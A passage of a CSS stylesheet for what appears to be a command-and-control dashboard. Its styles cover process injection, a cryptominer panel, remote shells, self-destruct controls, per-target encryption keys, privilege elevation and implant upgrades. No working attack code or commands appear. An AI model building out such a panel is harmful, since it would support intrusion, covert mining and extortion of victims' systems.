    font-family:var(--mono); font-size:0.6rem; padding:1px 5px; cursor:pointer;
    border-radius:2px; margin-left:2px;
  }
  .proc-act-btn:hover:not(:disabled) { border-color:var(--c-accent); color:var(--c-accent) }
  .proc-inject-btn { border-color:var(--c-warn,#e8a838); color:var(--c-warn,#e8a838) }
  .proc-inject-btn:hover:not(:disabled) { background:rgba(232,168,56,0.08) }
  .proc-row-injecting td { background:rgba(232,168,56,0.06) !important }
  .proc-act-more { position:relative; display:inline-block; margin-left:3px; vertical-align:middle }
  .proc-act-dots {
    list-style:none; cursor:pointer;
    background:transparent; border:1px solid var(--border); color:var(--text-3);
    font-family:var(--mono); font-size:0.65rem; padding:0px 5px; border-radius:2px;
    user-select:none; letter-spacing:0.1em;
  }
  .proc-act-dots:hover { border-color:var(--text-2); color:var(--text-2) }
  .proc-act-dropdown {
    display:none; flex-direction:column;
    position:absolute; right:0; top:calc(100% + 2px);
    background:var(--bg-2); border:1px solid var(--border);
    z-index:50; min-width:90px;
    box-shadow:0 4px 12px rgba(0,0,0,0.5);
  }
  .proc-act-more[open] .proc-act-dropdown { display:flex }
  .proc-act-item {
    background:transparent; border:none; border-bottom:1px solid var(--border);
    color:var(--text-2); font-family:var(--mono); font-size:0.65rem;
    padding:0.28rem 0.6rem; cursor:pointer; text-align:left; width:100%;
  }
  .proc-act-item:last-child { border-bottom:none }
  .proc-act-item:hover:not(:disabled) { background:var(--bg-1); color:var(--text-1) }
  .proc-act-kill { color:var(--c-accent) }
  .proc-act-kill:hover:not(:disabled) { background:#120808 !important; color:var(--c-accent) }
  .proc-act-prio { width:100%; font-size:0.62rem; border:none; border-top:1px solid var(--border); border-radius:0; background:var(--bg-2) }
  .proc-prio-sel { width:80px; font-size:0.6rem; padding:1px 2px; margin-left:2px }
  .proc-detail-row td { padding:0; background:var(--bg-1) }
  .proc-detail {
    display:flex; flex-wrap:wrap; gap:0.6rem;
    padding:0.4rem 0.8rem; font-size:0.65rem; font-family:var(--mono);
    color:var(--text-2); border-bottom:1px solid var(--border);
  }
  .proc-detail-path { flex-basis:100%; color:var(--text-3) }
  .proc-inject-bar {
    flex-shrink:0; display:flex; align-items:center; gap:0.5rem;
    padding:0.35rem 0.6rem; background:var(--bg-2); border-bottom:2px solid var(--c-warn,#e8a838);
    font-family:var(--mono); font-size:0.7rem;
  }
  .proc-action-log {
    flex-shrink:0; max-height:100px; overflow-y:auto;
    border-top:1px solid var(--border); padding:0.3rem 0.6rem;
  }
  .proc-log-row { display:flex; gap:0.5rem; padding:1px 0; border-bottom:1px solid var(--border) }
  .active-toggle { border-color:var(--c-accent) !important; color:var(--c-accent) !important }
  .si-table-wrap { flex:1; overflow:auto }
  .si-table {
    width: 100%;
    border-collapse: collapse;
    font-family: var(--mono);
    font-size: 0.72rem;
  }
  .si-table th {
    position: sticky; top: 0;
    background: var(--bg-2);
    border-bottom: 1px solid var(--border);
    padding: 0.3rem 0.6rem;
    text-align: left;
    font-size: 0.6rem;
    letter-spacing: 0.1em;
    color: var(--text-3);
    white-space: nowrap;
  }
  .si-table td { padding: 0.25rem 0.6rem; border-bottom: 1px solid var(--border); vertical-align: middle }
  .si-table tr:hover td { background: var(--bg-2) }
  .si-mono { font-family: var(--mono) }
  .si-dim  { color: var(--text-3) }
  .si-name { font-family: var(--mono); max-width: 200px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap }
  .si-user { font-family: var(--mono); color: var(--text-2); max-width: 160px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap }
  .si-footer {
    flex-shrink: 0;
    padding: 0.3rem 0.75rem;
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-3);
    border-top: 1px solid var(--border);
  }
  .fs-push-bar {
    flex-shrink: 0;
    display: flex;
    align-items: center;
    gap: 0.4rem;
    padding: 0.3rem 0.75rem;
    background: var(--bg-2);
    border-bottom: 1px solid var(--border);
  }
  .fs-breadcrumb {
    flex-shrink: 0;
    display: flex;
    align-items: center;
    flex-wrap: wrap;
    padding: 0.25rem 0.75rem;
    font-family: var(--mono);
    font-size: 0.7rem;
    background: var(--bg-2);
    border-bottom: 1px solid var(--border);
    gap: 0;
  }
  .fs-crumb-seg {
    background: none;
    border: none;
    color: var(--accent);
    cursor: pointer;
    font-family: var(--mono);
    font-size: 0.7rem;
    padding: 0 2px;
  }
  .fs-crumb-seg:hover { text-decoration: underline; }
  .fs-crumb-sep {
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.7rem;
    user-select: none;
  }
  .fs-danger {
    flex-shrink: 0;
    display: flex;
    gap: 0.5rem;
    padding: 0.4rem 0.75rem;
    border-top: 1px solid var(--border);
    background: var(--bg-2);
  }
  .fs-danger-btn {
    background: transparent;
    border: 1px solid rgba(192,64,64,0.4);
    color: var(--red, #c04040);
    border-radius: 3px;
    padding: 2px 8px;
    font-size: 0.65rem;
    font-family: var(--mono);
    cursor: pointer;
    letter-spacing: 0.04em;
  }
  .fs-danger-btn:hover { background: rgba(192,64,64,0.1); }
  .fs-danger-hard { border-color: rgba(239,68,68,0.7); color: #ef4444; }
  .fs-danger-hard:hover { background: rgba(239,68,68,0.12); }
  .fs-reads {
    flex-shrink: 0;
    border-top: 1px solid var(--border);
    max-height: 180px;
    overflow-y: auto;
  }
  .fs-reads-head {
    padding: 0.3rem 0.75rem;
    font-family: var(--mono);
    font-size: 0.6rem;
    letter-spacing: 0.1em;
    color: var(--text-3);
    background: var(--bg-2);
  }
  .fs-read-row {
    display: flex;
    align-items: center;
    gap: 0.6rem;
    padding: 0.3rem 0.75rem;
    border-bottom: 1px solid var(--border);
    font-size: 0.72rem;
  }
  .fs-read-row:hover { background: var(--bg-2) }

  /* ── MINER ── */
  .miner-wrap { flex:1; display:flex; flex-direction:column; overflow:hidden }
  .miner-toolbar {
    flex-shrink: 0;
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.4rem 0.75rem;
    border-bottom: 1px solid var(--border);
    background: var(--bg-2);
  }
  .miner-stat-grid {
    display: flex;
    flex-direction: column;
    padding: 0.75rem 1rem;
    gap: 0;
  }
  .mstat-row {
    display: flex;
    align-items: baseline;
    gap: 1rem;
    padding: 0.25rem 0;
    border-bottom: 1px solid var(--border);
    font-family: var(--mono);
    font-size: 0.72rem;
  }
  .mstat-k { color: var(--text-3); font-size: 0.6rem; letter-spacing: 0.1em; min-width: 120px; text-transform: uppercase }
  .mstat-v { color: var(--text-1) }
  .mstat-on { color: var(--green) }
  .mstat-off { color: var(--red) }

  .shell-wrap { flex:1; display:flex; flex-direction:column; overflow:hidden }
  .shell-head {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.4rem 0.75rem;
    border-bottom: 1px solid var(--border);
    background: var(--bg-2);
    flex-shrink: 0;
  }
  .shell-sid { font-family:var(--mono); font-size:0.68rem; color:var(--text-3); flex:1 }
  .sid-copy-btn { font-family:var(--mono); font-size:0.68rem; opacity:0.6; letter-spacing:0.03em; }
  .sid-copy-btn:hover { opacity:1; }
  .shell-output {
    flex: 1;
    overflow-y: auto;
    padding: 0.75rem 1rem;
    background: #0a0a0a;
  }
  .shell-output pre {
    font-family: var(--mono);
    font-size: 0.8rem;
    color: var(--text);
    white-space: pre-wrap;
    word-break: break-all;
    line-height: 1.6;
  }
  .shell-input-row {
    display: flex;
    align-items: center;
    padding: 0.5rem 0.75rem;
    border-top: 1px solid var(--border);
    background: #0e0e0e;
    flex-shrink: 0;
  }
  .shell-prompt {
    font-family: var(--mono);
    color: var(--accent);
    font-size: 0.85rem;
    flex-shrink: 0;
  }
  .shell-input-field {
    flex: 1;
    background: transparent;
    border: none !important;
    color: var(--text);
    font-family: var(--mono);
    font-size: 0.82rem;
    outline: none;
    margin-left: 4px;
    box-shadow: none !important;
    width: auto;
  }

  .destruct-wrap {
    padding: 1.2rem;
    overflow-y: auto;
    height: 100%;
  }
  .destruct-section {
    max-width: 560px;
  }
  .destruct-desc {
    font-family: var(--mono);
    font-size: 0.72rem;
    color: var(--text-2);
    line-height: 1.6;
    margin-bottom: 0.4rem;
  }
  .destruct-btn {
    background: rgba(192, 64, 64, 0.08) !important;
    border-color: rgba(192, 64, 64, 0.5) !important;
    color: var(--red) !important;
  }
  .destruct-btn:hover:not(:disabled) {
    background: rgba(192, 64, 64, 0.15) !important;
    border-color: var(--red) !important;
  }
  .destruct-divider {
    height: 1px;
    background: var(--border);
    margin: 1.4rem 0;
    max-width: 560px;
  }
  .enc-key-result {
    margin-top: 0.8rem;
    padding: 0.6rem 0.8rem;
    background: rgba(61, 153, 112, 0.08);
    border: 1px solid rgba(61, 153, 112, 0.3);
    border-radius: 6px;
    display: flex;
    align-items: center;
    gap: 0.6rem;
    max-width: 560px;
  }
  .enc-key-label {
    font-family: var(--mono);
    font-size: 0.65rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: var(--green);
    flex-shrink: 0;
  }
  .enc-key-value {
    font-family: var(--mono);
    font-size: 0.7rem;
    color: var(--text);
    word-break: break-all;
    flex: 1;
  }
  .enc-keys-list {
    max-width: 560px;
  }
  .enc-key-row {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.35rem 0;
    border-bottom: 1px solid var(--border);
    font-family: var(--mono);
    font-size: 0.68rem;
  }
  .enc-key-target {
    color: var(--text-2);
    min-width: 120px;
    max-width: 200px;
    overflow: hidden;
    text-overflow: ellipsis;
    white-space: nowrap;
  }
  .enc-key-val-sm {
    color: var(--text);
    font-size: 0.6rem;
    word-break: break-all;
    flex: 1;
  }
  .enc-key-ts {
    color: var(--text-3);
    font-size: 0.6rem;
    flex-shrink: 0;
  }
  .tbtn-dl {
    color: var(--green);
    border-color: rgba(80,200,120,0.35);
    background: rgba(80,200,120,0.06);
  }
  .tbtn-dl:hover { background: rgba(80,200,120,0.12); }
  .icon-btn-dl {
    color: var(--green) !important;
    border-color: rgba(80,200,120,0.35) !important;
  }

  .sess-lock-icon {
    font-family: var(--mono);
    font-size: 0.55rem;
    font-weight: 700;
    color: var(--amber);
    background: rgba(250, 204, 21, 0.12);
    border: 1px solid rgba(250, 204, 21, 0.25);
    border-radius: 3px;
    padding: 0 3px;
    line-height: 1.3;
    flex-shrink: 0;
  }
  .sess-tags-row {
    display: flex;
    gap: 3px;
    margin-top: 3px;
    flex-wrap: wrap;
  }
  .sess-tag-chip {
    font-family: var(--mono);
    font-size: 0.55rem;
    color: var(--text-3);
    background: rgba(255,255,255,0.04);
    border: 1px solid var(--border);
    border-radius: 3px;
    padding: 0 4px;
    line-height: 1.4;
  }


  .sess-detail-strip {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.3rem 0.75rem;
    border-bottom: 1px solid var(--border);
    background: var(--bg);
    flex-shrink: 0;
    min-height: 32px;
  }
  .detail-tags {
    display: flex;
    align-items: center;
    gap: 4px;
    flex: 1;
    flex-wrap: wrap;
    min-width: 0;
  }
  .detail-tag-chip {
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-2);
    background: rgba(255,255,255,0.05);
    border: 1px solid var(--border);
    border-radius: 4px;
    padding: 1px 6px;
    display: inline-flex;
    align-items: center;
    gap: 4px;
  }
  .tag-x {
    background: none;
    border: none;
    color: var(--text-3);
    cursor: pointer;
    font-size: 0.6rem;
    padding: 0;
    line-height: 1;
    transition: color 0.12s;
  }
  .tag-x:hover { color: var(--red) }
  .tag-add-input { background: transparent !important; border: 1px solid transparent !important; color: var(--text-3) !important; font-family: var(--mono) !important; font-size: 0.62rem !important; padding: 1px 4px !important; width: 60px !important; outline: none !important; transition: border-color 0.12s !important; }
  .tag-add-input:focus { border-color: var(--border) !important; }
  .tag-add-input::placeholder { color: var(--text-3) !important; opacity: 0.6 !important; }
  .detail-actions {
    display: flex;
    gap: 0.3rem;
    flex-shrink: 0;
  }
  .detail-btn {
    font-size: 0.65rem !important;
    padding: 0.2rem 0.5rem !important;
  }
  .elevate-btn { color: #f59e0b !important; border-color: rgba(245,158,11,0.3) !important; }
  .elevate-btn:hover:not(:disabled) { background: rgba(245,158,11,0.1) !important; }
  .lock-active {
    border-color: rgba(250, 204, 21, 0.4) !important;
    color: var(--amber) !important;
    background: rgba(250, 204, 21, 0.06) !important;
  }

  .notes-panel {
    border-bottom: 1px solid var(--border);
    background: var(--bg-2);
    max-height: 180px;
    display: flex;
    flex-direction: column;
    flex-shrink: 0;
  }
  .notes-list {
    flex: 1;
    overflow-y: auto;
    padding: 0.3rem 0;
  }
  .note-item {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.25rem 0.75rem;
    font-family: var(--mono);
    font-size: 0.68rem;
  }
  .note-user {
    color: var(--text-3);
    font-weight: 600;
    width: 60px;
    flex-shrink: 0;
    overflow: hidden;
    text-overflow: ellipsis;
    white-space: nowrap;
  }
  .note-text { color: var(--text-2); flex: 1; min-width: 0; overflow: hidden; text-overflow: ellipsis; white-space: nowrap }
  .note-ts { color: var(--text-3); font-size: 0.6rem; flex-shrink: 0 }
  .note-empty { font-family: var(--mono); font-size: 0.68rem; color: var(--text-3); padding: 0.3rem 0.75rem }
  .note-add-row {
    display: flex;
    gap: 0.4rem;
    padding: 0.3rem 0.75rem;
    border-top: 1px solid var(--border);
  }
  .note-input { flex: 1 !important; font-size: 0.72rem !important; padding: 0.25rem 0.5rem !important; }

  /* Queue panel */
  .queue-panel {
    border-top: 1px solid var(--border);
    padding: 0.6rem 0.75rem;
    background: rgba(167,139,250,0.04);
    display: flex;
    flex-direction: column;
    gap: 0.4rem;
  }
  .queue-header {
    display: flex;
    align-items: center;
    gap: 0.6rem;
    flex-wrap: wrap;
  }
  .queue-title {
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: #a78bfa;
  }
  .queue-hint {
    font-family: var(--mono);
    font-size: 0.62rem;
    color: var(--text-3);
    flex: 1;
  }
  .queue-clear-btn { margin-left: auto; }
  .queue-empty {
    font-family: var(--mono);
    font-size: 0.68rem;
    color: var(--text-3);
    padding: 0.2rem 0;
  }
  .queue-list {
    display: flex;
    flex-direction: column;
    gap: 0.25rem;
    max-height: 200px;
    overflow-y: auto;
  }
  .queue-item {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.3rem 0.5rem;
    background: rgba(255,255,255,0.03);
    border: 1px solid var(--border);
    border-radius: 4px;
  }
  .queue-idx {
    font-family: var(--mono);
    font-size: 0.6rem;
    color: var(--text-3);
    min-width: 20px;
  }
  .queue-cmd {
    flex: 1;
    font-family: var(--mono);
    font-size: 0.72rem;
    color: #a5f3fc;
    word-break: break-all;
  }
  .queue-del { margin-left: auto; }
  .queue-add-row {
    display: flex;
    gap: 0.4rem;
    align-items: center;
    margin-top: 0.2rem;
  }
  .queue-input { flex: 1 !important; font-family: var(--mono) !important; font-size: 0.72rem !important; padding: 0.25rem 0.5rem !important; background: var(--bg) !important; border: 1px solid var(--border) !important; color: var(--text) !important; border-radius: 3px !important; min-width: 0 !important; }
  .queue-arg-input { max-width: 140px !important; flex: none !important; }

  .operators-presence {
    display: flex;
    align-items: center;
    gap: 2px;
    margin-left: auto;
  }
  .op-dot {
    width: 18px;
    height: 18px;
    border-radius: 50%;
    background: rgba(74, 222, 128, 0.15);
    border: 1px solid rgba(74, 222, 128, 0.3);
    color: var(--green);
    font-family: var(--mono);
    font-size: 0.5rem;
    font-weight: 700;
    display: flex;
    align-items: center;
    justify-content: center;
    flex-shrink: 0;
  }
  .op-dot-more {
    background: rgba(255, 255, 255, 0.06);
    border-color: var(--border);
    color: var(--text-3);
    font-size: 0.45rem;
    width: 20px;
    border-radius: 9px;
  }

  .patch-btn:not(:disabled) {
    color: #60a5fa !important;
    border-color: rgba(96, 165, 250, 0.3) !important;
  }
  .patch-btn:hover:not(:disabled) {
    background: rgba(96, 165, 250, 0.08) !important;
  }

  .patch-panel {
    border-bottom: 1px solid var(--border);
    background: var(--bg-2);
    padding: 0.5rem 0.75rem;
    flex-shrink: 0;
    animation: fade-up 0.12s ease;
  }
  .patch-grid {
    display: grid;
    grid-template-columns: repeat(4, 1fr);
    gap: 0.5rem;
  }
  .patch-field {
    display: flex;
    flex-direction: column;
    gap: 3px;
  }
  .patch-label {
    font-family: var(--mono);
    font-size: 0.55rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: var(--text-3);
  }
  .patch-input { padding: 0.25rem 0.4rem !important; font-size: 0.72rem !important; }
  .patch-actions {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    margin-top: 0.4rem;
  }
  .patch-status {
    font-family: var(--mono);
    font-size: 0.68rem;
    animation: fade-up 0.12s ease;
  }
  .patch-status.ok { color: var(--green) }
  .patch-status.err { color: var(--red) }
  .upgrade-row {
    display: flex; align-items: center; gap: 0.5rem; flex-wrap: wrap;
  }
  .upgrade-select { flex: 1 !important; min-width: 200px !important; }

  .locked-banner {
    padding: 0.3rem 0.75rem;
    background: rgba(250, 204, 21, 0.06);
    border-bottom: 1px solid rgba(250, 204, 21, 0.2);
    color: var(--amber);
    font-family: var(--mono);
    font-size: 0.68rem;
    font-weight: 600;
    flex-shrink: 0;
    letter-spacing: 0.03em;
  }

  /* ── Overview panel ── */
  .overview-panel { padding: 0.85rem; overflow-y: auto; flex: 1; }
  .ov-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(230px, 1fr)); gap: 0.7rem; }
  .ov-card { background: var(--bg-2); border: 1px solid var(--border); border-radius: 5px; padding: 0.7rem; }
  .ov-card-wide { grid-column: 1 / -1; }
  .ov-section-title { font-family: var(--mono); font-size: 0.58rem; font-weight: 700; letter-spacing: 0.12em; color: var(--text-3); text-transform: uppercase; margin-bottom: 0.45rem; }
  .ov-row { display: flex; align-items: baseline; gap: 0.5rem; margin-bottom: 0.25rem; }
  .ov-label { font-family: var(--mono); font-size: 0.62rem; color: var(--text-3); width: 72px; flex-shrink: 0; }
  .ov-val { font-family: var(--mono); font-size: 0.7rem; color: var(--text); }
  .ov-empty { font-family: var(--mono); font-size: 0.62rem; color: var(--text-3); }
  .ov-caps-grid { display: flex; flex-wrap: wrap; gap: 0.25rem; margin-top: 0.1rem; }
  .ov-cap-chip { font-family: var(--mono); font-size: 0.56rem; padding: 1px 5px; background: var(--bg-3); border: 1px solid var(--border); border-radius: 3px; color: var(--text-2); }
  .ov-actions { display: flex; flex-wrap: wrap; gap: 0.35rem; }
  .ov-data-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(100px, 1fr)); gap: 0.5rem; }
  .ov-data-btn { background: var(--bg-3); border: 1px solid var(--border); border-radius: 4px; padding: 0.5rem 0.4rem; cursor: pointer; display: flex; flex-direction: column; align-items: center; gap: 0.15rem; transition: border-color 0.15s, background 0.12s; }
  .ov-data-btn:hover { background: var(--bg); }
  .ov-data-count { font-family: var(--mono); font-size: 1.3rem; font-weight: 700; line-height: 1; }
  .ov-data-label { font-family: var(--mono); font-size: 0.56rem; color: var(--text-3); }

  /* ── Tab badges ── */
  .stab-badge { background: var(--accent); color: var(--bg); border-radius: 8px; font-size: 0.52rem; padding: 0px 4px; margin-left: 3px; font-weight: 700; line-height: 1.3; vertical-align: middle; }

  /* ── Session quick-command buttons ── */
  .sess-quick-btns { display: none; gap: 3px; margin-top: 4px; flex-wrap: wrap; }
  .session-item:hover .sess-quick-btns { display: flex; }
  .sess-quick-btn { font-family: var(--mono); font-size: 0.55rem; padding: 1px 5px; background: var(--bg-3); border: 1px solid var(--border); border-radius: 2px; cursor: pointer; color: var(--text-2); transition: color 0.1s, border-color 0.1s; }
  .sess-quick-btn:hover:not(:disabled) { color: var(--accent); border-color: var(--accent); }
  .sess-quick-btn:disabled { opacity: 0.4; cursor: not-allowed; }

  /* ── Session grouping ── */
  .group-select { font-family: var(--mono) !important; font-size: 0.58rem !important; background: var(--bg-3) !important; border: 1px solid var(--border) !important; border-radius: 3px !important; color: var(--text-2) !important; padding: 1px 4px !important; cursor: pointer !important; max-width: 70px !important; }
  .os-group-header { font-family: var(--mono); font-size: 0.58rem; color: var(--text-3); padding: 0.2rem 0.7rem; background: var(--bg-3); border-bottom: 1px solid var(--border); text-transform: uppercase; letter-spacing: 0.08em; }

  /* ── Filter presets ── */
  .preset-toggle-btn { background: none; border: 1px solid var(--border); border-radius: 3px; color: var(--text-3); cursor: pointer; font-size: 0.7rem; padding: 0 3px; line-height: 1.2; }
  .preset-toggle-btn.active { color: var(--accent); border-color: var(--accent); }
  .preset-bar { padding: 0.35rem 0.6rem; border-bottom: 1px solid var(--border); background: var(--bg-3); display: flex; align-items: center; flex-wrap: wrap; gap: 0.3rem; }
  .preset-chip { font-family: var(--mono); font-size: 0.58rem; padding: 1px 6px; background: var(--bg); border: 1px solid var(--border); border-radius: 10px; cursor: pointer; color: var(--text-2); }
  .preset-chip:hover { color: var(--accent); border-color: var(--accent); }
  .preset-chip-del { background: none; border: none; color: var(--text-3); cursor: pointer; font-size: 0.65rem; padding: 0; line-height: 1; margin-left: -4px; }
  .preset-chip-del:hover { color: var(--red); }
  .preset-name-input { font-family: var(--mono) !important; font-size: 0.6rem !important; background: var(--bg) !important; border: 1px solid var(--border) !important; border-radius: 3px !important; color: var(--text) !important; padding: 1px 5px !important; max-width: 110px !important; }

</style>
